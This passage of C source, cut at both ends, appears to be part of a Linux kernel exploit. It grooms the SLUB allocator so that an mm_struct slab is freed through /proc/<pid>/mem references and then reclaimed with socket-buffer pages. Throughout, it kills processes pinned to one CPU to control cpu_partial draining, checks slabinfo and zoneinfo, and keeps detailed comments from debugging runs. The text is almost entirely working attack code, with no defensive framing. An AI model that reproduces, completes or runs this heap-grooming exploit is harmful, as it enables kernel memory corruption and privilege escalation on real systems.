                    pushes, GL_FIXED_PREFILL);
            fflush(stderr);
            for (;;)
                pause();
        }
    }
#else
    int dw_pre = 0;
    if (dw && dw_base >= 0) {
        for (int s = 0; s < GL_PREFILL && s < GL_DRAIN_SLABS; s++) {
            int idx = dw_base + s * (int)objects_per_slab + 1;
            if (idx <= 0 || idx >= dw_n || dw[idx] <= 0)
                continue;
            kill(dw[idx], SIGKILL);
            waitpid(dw[idx], NULL, 0);
            dw[idx] = -1;
            dw_pre++;
        }
        printf("[reclaim] prefill: %d push(es) on cpu %d before the freeze\n",
               dw_pre, GL_GROOM_CPU);
        fflush(stdout);
    }
#endif
#endif
#endif /* !GL_R6_CAPTURE_PREP */

#ifdef GL_NO_SHRINK
#ifndef GL_FIXED_GEOM
    /* Freeze the target slab with one of OUR objects, on this cpu.
     *
     * mm_struct's own free runs on whichever cpu performs the last mmdrop(),
     * which is not controllable: r8/r9/r10 all ended with cpu_slabs unchanged
     * after the kill, i.e. the freeze had landed on some other cpu's chain and
     * the drain here could never see it (pinning all 1025 leaker threads did
     * not help either).
     *
     * Freeing any object of the same FULL slab from a task pinned here freezes
     * the slab on THIS cpu's chain instead, deterministically.  The mm's own
     * free afterwards only adds to an already-frozen page, which does no list
     * work at all (mm/slub.c:3123 is false when was_frozen, so n stays NULL
     * and the function returns at 3172).
     */
    /* Which child shares the target slab?
     *
     * Fill order is pre[0], pre[1], ..., pre[pre_count-1], leaker, so the child
     * at slot k of the target slab is pre[pre_count-1-(s-1-k)] = pre[pre_count-s+k].
     * The freeze must use the child at slot 0, i.e. index pre_count - slot --
     * freezing pre[0] only works when the boundary scan put it in the same
     * slab, and with counters unavailable (device build) it does not.
     * Measured on gl-dsym-r6: with pre[0] the drain left partial=0, so
     * "!new.inuse && nr_partial >= min_partial" could never be satisfied. */
    size_t freeze_idx = 0;
#ifdef GL_FIXED_GEOM
    if (g_gl_slot == 0)
        /* G4 (review2): slot 0 means "the leaked object is the slab's first
         * object"; freezing pre[pre_count-0] is out of range, so freeze_idx
         * stays 0 and we freeze pre[0], which is NOT in the target slab.  The
         * discard then silently never happens (device builds allow slot 0 via
         * -DGL_MIN_SLOT=0).  Keep the old behaviour but say so loudly. */
        printf("[groom] WARN G4: slot=0 -> freeze index unknown; freezing "
               "pre[0] which is not in the target slab => discard will NOT "
               "happen (walk must be aborted by the discard guard)\n");
    if (g_gl_slot > 0 && (size_t)g_gl_slot <= pre_count)
        freeze_idx = pre_count - (size_t)g_gl_slot;

    /* Phase A: drain whatever is already on this cpu's chain, so the target's
     * own freeze starts from a known-empty chain.  14 pushes of one free
     * object each makes pobjects exceed cpu_partial (13) and put_cpu_partial()
     * calls unfreeze_partials() before inserting the 15th page. */
    if (0) {
        int pushed = 0;
        for (int s = 0; s < GL_PREFILL + 1; s++) {
            size_t idx = 1 + (size_t)s * objects_per_slab;
            if (!g_ballast || idx >= g_ballast_n || g_ballast[idx].pid <= 0)
                continue;
            kill(g_ballast[idx].pid, SIGKILL);
            waitpid(g_ballast[idx].pid, NULL, 0);
            g_ballast[idx].pid = -1;
            pushed++;
        }
        printf("[groom] phase A (pre-drain the chain): %d push(es)\n", pushed);
        fflush(stdout);
    }

    /* Populate the per-CPU partial chain without any slab counters.
     *
     * put_cpu_partial() drains only when the chain already holds more than
     * cpu_partial (13) pages, and a drain is what moves frozen pages -- and
     * discards the empty ones -- onto the node partial list.  The counter-based
     * groom gets this from the `dw` wave; here the ballast children serve: they
     * were forked in one long run, so child 1+36*s sits in a different slab for
     * every s.  Freeing one object in each of 13 of them fills the chain, the
     * target's own freeze becomes push 14, and one more push drains the chain
     * with the target on it. */
    {
        int pushes = 0;
        for (int s = 0; s < GL_FIXED_PREFILL; s++) {
            /* ballast slabs 0..GL_FIXED_PREFILL-1 */
            size_t idx = 1 + (size_t)s * objects_per_slab;
            if (idx >= g_ballast_n || !g_ballast || g_ballast[idx].pid <= 0)
                continue;
            kill(g_ballast[idx].pid, SIGKILL);
            waitpid(g_ballast[idx].pid, NULL, 0);
            g_ballast[idx].pid = -1;
            pushes++;
        }
        printf("[groom] fixed-geometry prefill: %d push(es) from ballast\n",
               pushes);
        fflush(stdout);
    }
#endif
    if (pre_count > 0 && pre[freeze_idx].pid > 0) {
        kill(pre[freeze_idx].pid, SIGKILL);
        waitpid(pre[freeze_idx].pid, NULL, 0);
        pre[freeze_idx].pid = -1;
        /* The object is only freed once the last reference goes: the parent
         * still holds /proc/<pid>/mem, and proc_mem_open() did mmgrab(), so
         * killing the task is not enough.  Closing the fd is the free, and it
         * must happen here on the groom cpu so the freeze lands on this cpu's
         * partial chain. */
        if (pre[freeze_idx].mem_fd >= 0) {
            close(pre[freeze_idx].mem_fd);
            pre[freeze_idx].mem_fd = -1;
        }
        printf("[reclaim] target slab frozen by pre[%zu] (slot=%ld) on cpu %d\n",
               freeze_idx, g_gl_slot, GL_GROOM_CPU);
        fflush(stdout);
#ifdef GL_FIXED_GEOM
        /* One more push: the pre-insertion chain count is now above cpu_partial,
         * so put_cpu_partial() drains -- taking the target page (frozen, still
         * non-empty) onto the node partial list, which is what makes the later
         * "empty it" free reach discard_slab(). */
        {
            int pushed = 0;
            for (int k = 0; k < GL_FIXED_DRAIN_PUSHES; k++) {
                /* the ballast slab right after the prefill window */
                size_t idx = 1 + (size_t)(GL_FIXED_PREFILL + k) * objects_per_slab;
                if (!g_ballast || idx >= g_ballast_n || g_ballast[idx].pid <= 0)
                    continue;
                kill(g_ballast[idx].pid, SIGKILL);
                waitpid(g_ballast[idx].pid, NULL, 0);
                g_ballast[idx].pid = -1;
                pushed++;
            }
            (void)pushed;
        }
#endif

        /* If one free did not move cpu_slabs, try two more of the target
         * slab: a slab that already had a free object never freezes again on a
         * later free (3123 is false), so a single silent free is enough to tell
         * us the slab was not full. */
        for (int extra = 1; extra <= 2 && extra < (int)pre_count; extra++) {
            if (pre[extra].pid <= 0)
                continue;
            kill(pre[extra].pid, SIGKILL);
            waitpid(pre[extra].pid, NULL, 0);
            pre[extra].pid = -1;
            if (pre[extra].mem_fd >= 0) {
                close(pre[extra].mem_fd);
                pre[extra].mem_fd = -1;
            }
            report_mm_cache("DIAG extra pre free (want +1 once)");
        }

        /* Discriminator: a wave child keeps no /proc/<pid>/mem fd, so killing
         * it frees its object immediately.  If THIS raises cpu_slabs while the
         * pre/post frees did not, the fd close is what is not freeing. */
        if (dw && dw_base >= 0) {
            int s = GL_PREFILL;
            int idx = dw_base + s * (int)objects_per_slab + 1;
            if (idx > 0 && idx < dw_n && dw[idx] > 0) {
                kill(dw[idx], SIGKILL);
                waitpid(dw[idx], NULL, 0);
                dw[idx] = -1;
                report_mm_cache("DIAG control: wave free (want +1)");
            }
        }

        /* Control: freeze a slab we know nothing else raced for -- the first
         * object of `post`, which sits in the slab right after the target.
         * If this control DOES raise cpu_slabs while the target did not, the
         * freeze machinery still works here and the target slab simply is not
         * full (fill order off by one).  If neither raises it, the free itself
         * is not happening. */
        if (objects_per_slab > 0 && post[0].pid > 0) {
            kill(post[0].pid, SIGKILL);
            waitpid(post[0].pid, NULL, 0);
            post[0].pid = -1;
            if (post[0].mem_fd >= 0) {
                close(post[0].mem_fd);
                post[0].mem_fd = -1;
            }
            report_mm_cache("DIAG control: post[0] freed (want +1)");
        }
    }
#endif /* !GL_FIXED_GEOM */
#endif

#ifndef GL_FIXED_GEOM
    if (leak.pid > 0) {
        /* Re-pin the leaker to the groom cpu BEFORE killing it.
         *
         * start_ksnitch_child() deliberately widens the leaker's affinity so
         * its 1024-thread pile can use every vCPU.  But the leaker is also the
         * task whose exit frees object 35 of the target slab, and that first
         * free is what FREEZES the slab -- onto whichever cpu runs it.  SLUB's
         * frozen list is per-cpu, so if the freeze lands somewhere other than
         * the groom cpu, the drain we fire later on the groom cpu never sees
         * the slab and it can never be discarded.  That is the last piece that
         * made the ported pipeline discard nothing at all. */
        int npin = pin_threads(leak.pid, GL_GROOM_CPU);
        printf("[reclaim] leaker: %d thread(s) pinned to cpu %d for its exit\n",
               npin, GL_GROOM_CPU);
        if (npin <= 0)
            perror("pin_threads (leaker)");
        fflush(stdout);
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
        leak.pid = -1;
    }
    if (leak.mem_fd >= 0) {
        close(leak.mem_fd);
        leak.mem_fd = -1;
    }
    /* Let the exit and the deferred mmput workqueue finish while the CPUs are
     * still held by our threads. */
    /* Now release every active_mm borrow so the mm object itself is freed and
     * the target slab can actually be emptied.  This no longer decides where
     * the freeze happened -- pre[0] did that -- but it does decide whether the
     * slab ever reaches inuse == 0. */
    usleep(50000);
    report_mm_cache("DIAG before churn (want cpu_slabs unchanged)");
    drop_active_mm();
    usleep(100000);
    drop_active_mm();
    report_mm_cache("DIAG after churn (want cpu_slabs unchanged)");

#ifdef GL_NO_SHRINK
    /* The target page is still frozen on this cpu's chain (the leaker's free
     * went into an already-frozen page, which does no list work), and the
     * mm_count references are gone, so its object is really free now.  This
     * push is the one that drains: the pre-insertion chain count already
     * exceeds cpu_partial, and the target page is on that chain.  Do it here,
     * as late as possible, so the page spends the churn frozen (immune to
     * acquire_slab) rather than sitting on the node list. */
    if (dw && dw_base >= 0) {
        for (int s = GL_PREFILL; s < GL_PREFILL + GL_DRAIN_PUSHES &&
                                 s < GL_DRAIN_SLABS; s++) {
            int idx = dw_base + s * (int)objects_per_slab + 1;
            if (idx <= 0 || idx >= dw_n || dw[idx] <= 0)
                continue;
            kill(dw[idx], SIGKILL);
            waitpid(dw[idx], NULL, 0);
            dw[idx] = -1;
            dw_fired++;
        }
        printf("[reclaim] drain push(es)=%d with the target on the chain\n",
               dw_fired);
        fflush(stdout);
    }
    report_mm_cache("DIAG after drain (target on node list)");
#endif

    /* DIAGNOSTIC: force every remaining active_mm borrow to be released.
     *
     * A CPU that switches from a user task to a kernel thread does
     * mmgrab(prev->active_mm) (kernel/sched/core.c:3634) and only drops it in
     * finish_task_switch() when THAT kernel thread is next switched out.  If it
     * is asleep, the reference survives indefinitely, which is exactly the
     * mm_users=0 / mm_count=1 state GDB keeps showing.
     *
     * Offlining a CPU migrates every task off it, so each one is switched out
     * and drops its borrow.  This is root-only (which is fine for a diagnostic);
     * the point is to decide whether the reclaim chain works once mm_count is
     * really zero. */
    if (g_offline_diag) {
        for (int cpu = 1; cpu < occ_cpu; cpu++) {
            char path[80];
            snprintf(path, sizeof path,
                     "/sys/devices/system/cpu/cpu%d/online", cpu);
            int fd = open(path, O_WRONLY);
            if (fd >= 0) {
                ssize_t w = write(fd, "0", 1);
                close(fd);
                if (w == 1)
                    printf("[diag] offlined cpu%d\n", cpu);
            }
        }
        usleep(300000);
    }

    /* The mm is only free once every CPU has switched away from it (see
     * drop_active_mm).  Do this BEFORE anything that could discard the slab, so
     * the last object is really gone when the discard check runs. */
    report_mm_cache("DIAG after leak close");
#endif /* !GL_FIXED_GEOM */

#ifdef GL_R6_CAPTURE_PREP
    int burst_sends = 0;
    long dma_after_burst = -1;
    long mm_after_free = -1;
    g_reclaim_ok = 0;
    {
        int r6_leak_mem_fd = -1;
        long r6_pad = 0, r6_dummy_sent = 0, r6_seed_sent = 0;
        long r6_target_skb = 0, r6_N = 0, r6_keep_count = 0, r6_discard_count = 0;
        long r6_F_init = 0, r6_F_after = 0, r6_A0 = 0, r6_A0_req = 0;
        long r6_C_des = 0, r6_scratch_pages = 0;
        long r6_A_floor = 0, r6_max_hh_eff = 0, r6_A_post = 0;
        long r6_D = 0, r6_per_cap = 0, r6_maxmsgs = 0;
        long r6_F4k_phase1 = 0, r6_A_phase1 = 0, r6_skbfree_phase1 = 0;
        long r6_sent_phase1 = 0;
        long r6_reset_kills = 0, r6_reset_drop = -1;
        long r6_seed_dma_free = 0, r6_seed_f4k = 0;
        struct r6_confirm_res r6_cres_2a, r6_cres_final;
        struct r6_slab_snap r6_ss0, r6_spw, r6_seed_pre, r6_seed_post;
        struct r6_slab_snap r6_pre_s, r6_post_s;
        struct r6_zone_snap r6_z_init, r6_z_fi, r6_zpw, r6_pre_z, r6_post_z;
        long r6_f4k0 = 0, r6_f4k_pw = 0, r6_f4k_2a = 0, r6_f4k_final = 0;
        long r6_f4k_post = 0;
        long r6_mm_pre_slabs = 0, r6_mm_pre_objs = 0, r6_mm_pre_active = 0;
        long r6_skb_pre_ns = 0, r6_skb_pre_no = 0;
        long r6_dma_pre_ns = 0, r6_dma_pre_no = 0;
        long r6_pcp0 = 0, r6_pcp_high = 0, r6_pcp1 = 0;
        long r6_free_pre = 0, r6_free_post = 0, r6_A_final = 0;

        /* ---- step 0: pin CPU2, memory locks, warm capture stream ---- */
        {
            cpu_set_t one;
            CPU_ZERO(&one);
            CPU_SET(GL_GROOM_CPU, &one);
            if (sched_setaffinity(0, sizeof(one), &one) != 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "sched_setaffinity CPU%d failed errno=%d",
                          GL_GROOM_CPU, errno);
            int c = sched_getcpu();
            if (c != GL_GROOM_CPU)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "sched_getcpu=%d want=%d", c, GL_GROOM_CPU);
        }
        {
            struct rlimit ml;
            if (getrlimit(RLIMIT_MEMLOCK, &ml) != 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "getrlimit(RLIMIT_MEMLOCK) errno=%d", errno);
            if (ml.rlim_max != RLIM_INFINITY && ml.rlim_max < 65536)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "RLIMIT_MEMLOCK hard=%llu < 65536",
                          (unsigned long long)ml.rlim_max);
            if (ml.rlim_cur != RLIM_INFINITY && ml.rlim_cur < 65536) {
                rlim_t want = (ml.rlim_max == RLIM_INFINITY ||
                               ml.rlim_max > (1u << 20))
                                  ? (rlim_t)(1u << 20)
                                  : ml.rlim_max;
                ml.rlim_cur = want;
                if (setrlimit(RLIMIT_MEMLOCK, &ml) != 0 ||
                    getrlimit(RLIMIT_MEMLOCK, &ml) != 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "RLIMIT_MEMLOCK raise failed errno=%d",
                              errno);
            }
            if (ml.rlim_cur != RLIM_INFINITY && ml.rlim_cur < 65536)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "RLIMIT_MEMLOCK cur=%llu < 65536",
                          (unsigned long long)ml.rlim_cur);
        }
        if (mlock(r6_cap_payload, GL_R6_CAP_LEN) != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "mlock cap_payload failed errno=%d", errno);
        if (mlock(r6_drain_payload, GL_R6_DRAIN_LEN) != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "mlock drain_payload failed errno=%d", errno);
        {
            long lck = r6_vmlck_kb();
            if (lck < 0 || lck * 1024 < 36864)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "VmLck=%ld kB < 36 kB (want >=36864 B)", lck);
        }
        {
            errno = 0;
            ssize_t ws = send(r6_cap[0], r6_warm_buf, 1024, MSG_DONTWAIT);
            if (ws != 1024) {
                int e = errno;
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "cap warm send rc=%zd errno=%d (%s)", ws, e,
                          strerror(e));
            }
            size_t got = 0;
            while (got < 1024) {
                ssize_t rr = recv(r6_cap[1], r6_warm_buf + got, 1024 - got, 0);
                if (rr <= 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "cap warm recv rc=%zd errno=%d", rr, errno);
                got += (size_t)rr;
            }
        }
#ifndef GL_DEVICE_BUILD
        if (r6_test_mode_is("ORDER3") || r6_test_mode_is("TPL_MULTI")) {
            for (int k = 0; k < 2; k++) {
                if (r6_pair_create(r6_test_o3_pair[k], SOCK_DGRAM) != 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "ORDER3 early pair create failed errno=%d",
                              errno);
                errno = 0;
                ssize_t ts = send(r6_test_o3_pair[k][0], r6_test_48k,
                                  48832, MSG_DONTWAIT);
                if (ts != 48832)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "ORDER3 early send=%zd errno=%d", ts, errno);
            }
        }
#endif
        if (r6_zone_read(&r6_z_init) != 0 || r6_z_init.hh != g_r6_hh0 ||
            r6_z_init.pcp_batch[GL_GROOM_CPU] <= 8 ||
            r6_z_init.pcp_high[GL_GROOM_CPU] <= 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "step0 zone precheck failed hh=%ld hh0=%ld "
                      "batch=%ld high=%ld", r6_z_init.hh, g_r6_hh0,
                      r6_z_init.pcp_batch[GL_GROOM_CPU],
                      r6_z_init.pcp_high[GL_GROOM_CPU]);

        /* ---- step 1: O_PATH guards for 70 refs + 16 ballast + A ---- */
        if (objects_per_slab != 36 || pre_count != 35 || g_pad_n != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "fixed geometry mismatch objects_per_slab=%zu "
                      "pre_count=%zu pad_n=%zu", objects_per_slab,
                      pre_count, g_pad_n);
        if (!g_ballast ||
            g_ballast_n < (size_t)(1 + 31 * 36 + 1))
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "ballast missing n=%zu want>=%d", g_ballast_n,
                      1 + 31 * 36 + 1);
        if (leak.pid <= 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP", "leak.pid=%d invalid",
                      (int)leak.pid);
        g_r6_a_path_fd = open_mem_path(leak.pid);
        if (g_r6_a_path_fd < 0) {
            printf("[reclaim] FATAL: open(O_PATH) /proc/%d/mem failed: %s; "
                   "fail-closed pause\n", (int)leak.pid, strerror(errno));
            fflush(stdout);
            for (;;)
                pause();
        }
        {
            int refidx = 0;
            for (size_t i = 0; i < pre_count; i++) {
                struct proc_ref *r = &pre[i];
                if (r->pid <= 0 || r->mem_fd >= 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "pre[%zu] bad pid=%d memfd=%d", i,
                              (int)r->pid, r->mem_fd);
                if (refidx >= GL_R6_REF_COUNT)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "too many refs pre");
                int mf = -1, pf = -1;
                r6_open_guards(r->pid, &mf, &pf);
                r->mem_fd = mf;
                g_r6_ref_path_fd[refidx++] = pf;
            }
            for (size_t i = 0; i + 1 < objects_per_slab; i++) {
                struct proc_ref *r = &post[i];
                if (r->pid <= 0 || r->mem_fd >= 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "post[%zu] bad pid=%d memfd=%d", i,
                              (int)r->pid, r->mem_fd);
                if (refidx >= GL_R6_REF_COUNT)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "too many refs post");
                int mf = -1, pf = -1;
                r6_open_guards(r->pid, &mf, &pf);
                r->mem_fd = mf;
                g_r6_ref_path_fd[refidx++] = pf;
            }
            if (refidx != GL_R6_REF_COUNT)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "ref count=%d want=%d", refidx,
                          GL_R6_REF_COUNT);
        }
        for (int k = 0; k < GL_R6_BALLAST_REF; k++) {
            int s = 13 + k;
            size_t idx = 1 + (size_t)s * objects_per_slab;
            if (idx >= g_ballast_n || g_ballast[idx].pid <= 0 ||
                g_ballast[idx].mem_fd >= 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "ballast s=%d idx=%zu bad", s, idx);
            int mf = -1, pf = -1;
            r6_open_guards(g_ballast[idx].pid, &mf, &pf);
            g_ballast[idx].mem_fd = mf;
            g_r6_ballast_path_fd[k] = pf;
        }

        /* ---- step 2: A memfd, kill A, clear active_mm borrows ---- */
        r6_leak_mem_fd = open_mem(leak.pid);
        if (r6_leak_mem_fd < 0) {
            printf("[reclaim] FATAL: open /proc/%d/mem failed: %s; "
                   "fail-closed pause\n", (int)leak.pid, strerror(errno));
            fflush(stdout);
            for (;;)
                pause();
        }
        r6_check_same_inode(r6_leak_mem_fd, g_r6_a_path_fd, leak.pid);
        printf("[reclaim] r6-guards: A memfd=%d pathfd=%d refs=70 "
               "ballast=16\n", r6_leak_mem_fd, g_r6_a_path_fd);
        fflush(stdout);
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
        leak.pid = -1;
        usleep(50000);
        drop_active_mm();
        usleep(100000);
        drop_active_mm();
        if (r6_monitor_check("post-A-churn") != 0)
            r9_retry_exit(5);

        /* ---- step 3: kill 70 refs + 16 ballast tasks (memfds held) ---- */
        {
            int killed = 0;
            for (size_t i = 0; i < pre_count; i++) {
                if (pre[i].pid > 0) {
                    kill(pre[i].pid, SIGKILL);
                    waitpid(pre[i].pid, NULL, 0);
                    pre[i].pid = -1;
                    killed++;
                }
            }
            for (size_t i = 0; i + 1 < objects_per_slab; i++) {
                if (post[i].pid > 0) {
                    kill(post[i].pid, SIGKILL);
                    waitpid(post[i].pid, NULL, 0);
                    post[i].pid = -1;
                    killed++;
                }
            }
            for (int k = 0; k < GL_R6_BALLAST_REF; k++) {
                int s = 13 + k;
                size_t idx = 1 + (size_t)s * objects_per_slab;
                if (g_ballast[idx].pid > 0) {
                    kill(g_ballast[idx].pid, SIGKILL);
                    waitpid(g_ballast[idx].pid, NULL, 0);
                    g_ballast[idx].pid = -1;
                    killed++;
                }
            }
            if (killed != 86)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "K2 kill count=%d want=86", killed);
        }
        __atomic_store_n(&g_occ_stop, 1, __ATOMIC_RELEASE);
        for (int i = 0; i < occ_made; i++)
            pthread_join(occ_tids[i], NULL);
        usleep(1000000);
        if (r6_monitor_check("post-K2a") != 0)
            r9_retry_exit(5);

        /* ---- step 3b: reset CPU2 mm_struct cpu_partial chain ---- */
        {
            struct r6_slab_snap rs0, rs1;
#ifndef GL_DEVICE_BUILD
            int r6_test_hold_fd = -1;
            if (r6_test_mode_is("STEP3B")) {
                size_t idx0 = 1 + (size_t)0 * objects_per_slab;
                r6_test_hold_fd = open_mem(g_ballast[idx0].pid);
                if (r6_test_hold_fd < 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "STEP3B hook open_mem failed errno=%d",
                              errno);
                printf("[r6-test] STEP3B holding memfd=%d for ballast s=0\n",
                       r6_test_hold_fd);
                fflush(stdout);
            }
            (void)r6_test_hold_fd;
#endif
            if (r6_slab_read(&rs0) != 0 || !rs0.mm.ok)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "step3b pre slabinfo unreadable");
            long base_ns = rs0.mm.num_slabs;
            long base_no = rs0.mm.num_objs;
            long base_act = rs0.mm.active_objs;
            int order[16];
            for (int i = 0; i < 13; i++)
                order[i] = i;
            for (int i = 0; i < 3; i++)
                order[13 + i] = 29 + i;
            int done = 0;
            for (int p = 0; p < 16 && !done; p++) {
                int s = order[p];
                size_t idx = 1 + (size_t)s * objects_per_slab;
                if (!g_ballast || idx >= g_ballast_n ||
                    g_ballast[idx].pid <= 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "step3b ballast s=%d missing", s);
                kill(g_ballast[idx].pid, SIGKILL);
                waitpid(g_ballast[idx].pid, NULL, 0);
                g_ballast[idx].pid = -1;
                if (r6_slab_read(&rs1) != 0 || !rs1.mm.ok)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "step3b slabinfo unreadable after s=%d", s);
                if (rs1.mm.num_slabs != base_ns ||
                    rs1.mm.num_objs != base_no)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "step3b mm slab count changed "
                              "(%ld/%ld -> %ld/%ld) s=%d", base_ns,
                              base_no, rs1.mm.num_slabs,
                              rs1.mm.num_objs, s);
                r6_reset_kills = p + 1;
                long drop = base_act - rs1.mm.active_objs;
                if (drop >= 8) {
                    r6_reset_drop = drop;
                    done = 1;
                    break;
                }
            }
            if (!done)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "step3b reset not observed in 16 kills "
                          "(base_active=%ld last_active=%ld)", base_act,
                          rs1.mm.active_objs);
        }

        /* ---- step 4a: K3 precheck (target slab still FULL) ---- */
        if (r6_slab_read(&r6_ss0) != 0 || !r6_ss0.mm.ok ||
            !r6_ss0.skbuff.ok || !r6_ss0.dma4k.ok)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "step4a slabinfo parse failed");
        if (r6_zone_read(&r6_z_init) != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "step4a zoneinfo parse failed");
        if (r6_z_init.hh != g_r6_hh0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "step4a hh=%ld want hh0=%ld", r6_z_init.hh,
                      g_r6_hh0);
        if (r6_z_init.pcp_batch[GL_GROOM_CPU] <= 8 ||
            r6_z_init.pcp_high[GL_GROOM_CPU] <= 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "step4a CPU%d batch=%ld high=%ld invalid",
                      GL_GROOM_CPU, r6_z_init.pcp_batch[GL_GROOM_CPU],
                      r6_z_init.pcp_high[GL_GROOM_CPU]);
        if (r6_ss0.mm.objperslab != (long)objects_per_slab ||
            r6_ss0.mm.pagesperslab != 8 ||
            r6_ss0.dma4k.objperslab != 8 ||
            r6_ss0.dma4k.pagesperslab != 8)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "step4a slab geometry mm=%ld/%ld dma4k=%ld/%ld",
                      r6_ss0.mm.objperslab, r6_ss0.mm.pagesperslab,
                      r6_ss0.dma4k.objperslab,
                      r6_ss0.dma4k.pagesperslab);
        if (r6_f4k_calc(&r6_ss0.dma4k, &r6_f4k0) != 0 || r6_f4k0 != 0)
            r6_abortf(5, "ABORT-CAPTURE-PREP",
                      "step4a dma4k F4k=%ld !=0/valid", r6_f4k0);
        {
            long wm = r6_read_long_file("/proc/sys/net/core/wmem_max");
            if (wm < 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "wmem_max unreadable errno=%d", errno);
        }
        {
            int mc = r6_memcg_root();
            if (mc != 1)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "memcg root check failed rc=%d", mc);
        }

        /* ---- step 4b: dma4k leading pad + 8 seed groups, then one-shot
         *              skbuff prewarm ---- */
        {
            long initial_objs = r6_ss0.dma4k.num_objs;
            r6_pad = initial_objs + 64;
            if (r6_pad < 256)
                r6_pad = 256;
            r6_pad = ((r6_pad + 7) / 8) * 8;
            int sd_snd = 0;
            socklen_t sdl = sizeof(sd_snd);
            if (getsockopt(r6_seeddummy[0], SOL_SOCKET, SO_SNDBUF,
                           &sd_snd, &sdl) < 0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "seed getsockopt SNDBUF failed errno=%d", errno);
            if ((long long)(r6_pad + 120) * 4608 >= (long long)sd_snd)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "seed capacity %lld*4608 >= sndbuf %d",
                          (long long)(r6_pad + 120), sd_snd);
            for (long i = 0; i < r6_pad; i++)
                r6_send_drain_payload(r6_seeddummy[0], "seed-pad");
            r6_dummy_sent += r6_pad;
            {
                struct r6_slab_snap t;
                long f;
                if (r6_slab_read(&t) != 0 || !t.dma4k.ok ||
                    r6_f4k_calc(&t.dma4k, &f) != 0 || f != 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "after pad dma4k F4k=%ld !=0/valid", f);
            }
            for (int g = 0; g < 8; g++) {
                for (int j = 0; j < 8; j++) {
                    r6_send_drain_payload(r6_seeddummy[0], "seed-dummy");
                    r6_dummy_sent++;
                }
                r6_send_drain_payload(r6_seed[0], "seed");
                r6_seed_sent++;
                for (int j = 0; j < 7; j++) {
                    r6_send_drain_payload(r6_seeddummy[0], "seed-dummy");
                    r6_dummy_sent++;
                }
            }
            {
                struct r6_slab_snap t;
                long f;
                if (r6_slab_read(&t) != 0 || !t.dma4k.ok ||
                    r6_f4k_calc(&t.dma4k, &f) != 0 || f != 0)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "after seed groups dma4k F4k=%ld !=0/valid",
                              f);
            }
            if (r6_seed_sent != 8)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "seed_sent=%ld want=8", r6_seed_sent);
            if (r6_zone_read(&r6_z_fi) != 0 ||
                r6_z_fi.hh != g_r6_hh0)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "pre-prewarm zoneinfo failed hh=%ld",
                          r6_z_fi.hh);
            r6_F_init = r6_z_fi.free_p;
            long long fl_i = r6_zone_a_floor(&r6_z_fi);
            if (r6_zone_A(&r6_z_fi) < fl_i)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "pre-prewarm A=%ld < floor=%lld",
                          r6_zone_A(&r6_z_fi), fl_i);
            long long C_est = fl_i + g_r6_hh0 + r6_z_fi.cma + 4096;
            long long X = (long long)r6_F_init - 2 * C_est + 16384;
            if (X < 0)
                X = 0;
            long long tskb = (X * 10 + 12) / 13;
            long long Nll = (tskb * 8 + 6) / 7 + 4096;
            long long keep = (Nll - 1) / 8 + 1;
            long long disc = Nll - keep;
            if (tskb > 0x7fffffffLL || Nll > 0x7fffffffLL)
                r6_abortf(5, "ABORT-CAPTURE-PREP",
                          "prewarm sizes too large target=%lld N=%lld",
                          tskb, Nll);
            r6_target_skb = (long)tskb;
            r6_N = (long)Nll;
            r6_keep_count = (long)keep;
            r6_discard_count = (long)disc;
            {
                long long wc[8] = {0, 0, 0, 0, 0, 0, 0, 0};
                for (long long i = 0; i < Nll; i++) {
                    int dst = (i % 8 == 0) ? 0 : (int)(i % 7 + 1);
                    wc[dst]++;
                }
                if (wc[0] != keep)
                    r6_abortf(5, "ABORT-CAPTURE-PREP",
                              "prewarm keep count mismatch %lld != %lld",
                              wc[0], keep);
                for (int j = 0; j < 8; j++) {
                    int snd = 0;
                    socklen_t sl = sizeof(snd);
